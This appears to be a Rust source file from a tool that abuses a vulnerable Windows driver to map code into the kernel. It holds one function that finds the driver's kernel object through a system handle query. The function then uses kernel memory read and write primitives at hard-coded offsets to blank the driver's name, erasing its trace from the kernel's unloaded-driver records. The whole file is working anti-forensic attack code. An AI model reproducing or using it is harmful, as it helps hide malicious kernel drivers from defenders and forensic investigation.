use ntapi::ntexapi::{NtQuerySystemInformation, SystemExtendedHandleInformation, SYSTEM_HANDLE_INFORMATION_EX};
use peload_rs::backend::LoaderBackend;
use windows_sys::Win32::Foundation::{STATUS_INFO_LENGTH_MISMATCH, UNICODE_STRING};
use windows_sys::Win32::System::Threading::GetCurrentProcessId;
use winkernl_rs::nt_success;
use crate::DriverMap;
use crate::mapper::err::MapErr;
use crate::mapper::VulnDriverMap;

impl<'a, T: DriverMap> VulnDriverMap<'a, T> {
    pub fn clear_mm_unload_driver(&mut self) -> Result<(), MapErr<T::E>> {
        #[cfg(feature = "logs")]
        log::info!("Clearing MmUnloadDriver...");
        unsafe {
            let mut buf = vec![0u8; 160];
            let mut buf_size = buf.len() as u32;
            let mut status = NtQuerySystemInformation(SystemExtendedHandleInformation, buf.as_mut_ptr() as _, buf_size, &raw mut buf_size);
            while status == STATUS_INFO_LENGTH_MISMATCH {
                buf.resize(buf_size as usize, 0);
                status = NtQuerySystemInformation(SystemExtendedHandleInformation, buf.as_mut_ptr() as _, buf_size, &raw mut buf_size);
            }

            if !nt_success(status) {
                return Err(MapErr::NtQueryFailed(status))
            }

            let mut object = None;
            let sys_handle_info = &*(buf.as_ptr() as *const SYSTEM_HANDLE_INFORMATION_EX);
            let handles = core::slice::from_raw_parts(sys_handle_info.Handles.as_ptr(), sys_handle_info.NumberOfHandles as usize);
            let current_pid = GetCurrentProcessId();
            for handle in handles {
                if handle.UniqueProcessId as u32 != current_pid {
                    continue;
                }
                if handle.HandleValue as u64 == self.driver.handle() as u64 {
                    #[cfg(feature = "logs")]
                    log::debug!("handle found ({:#x})", handle.Object as u64);
                    object = Some(handle.Object as u64);
                    break
                }
            }
            let object = object.ok_or(MapErr::ObjectHandleNotFound)?;

            let device_object = self.read_memory_t::<u64>(object + 8)?;
            let driver_object = self.read_memory_t::<u64>(device_object + 8)?;
            let driver_section = self.read_memory_t::<u64>(driver_object + 0x28)?;
            let mut driver_base_name = self.read_memory_t::<UNICODE_STRING>(driver_section + 0x58)?;
            #[cfg(feature = "logs")]
            {
                log::debug!("device object at address {:#x}", device_object);
                log::debug!("driver object at address {:#x}", driver_object);
                log::debug!("driver section at address {:#x}", driver_section);
                log::debug!("driver base name found at address {:#x} - len = {:#x}", driver_base_name.Buffer as u64, driver_base_name.Length);
            }
            driver_base_name.Length = 0;
            self.write_memory_t(driver_section + 0x58, driver_base_name)?;
        }
        #[cfg(feature = "logs")]
        log::info!("MmUnloadDriver cleanup completed successfully");

        Ok(())
    }
}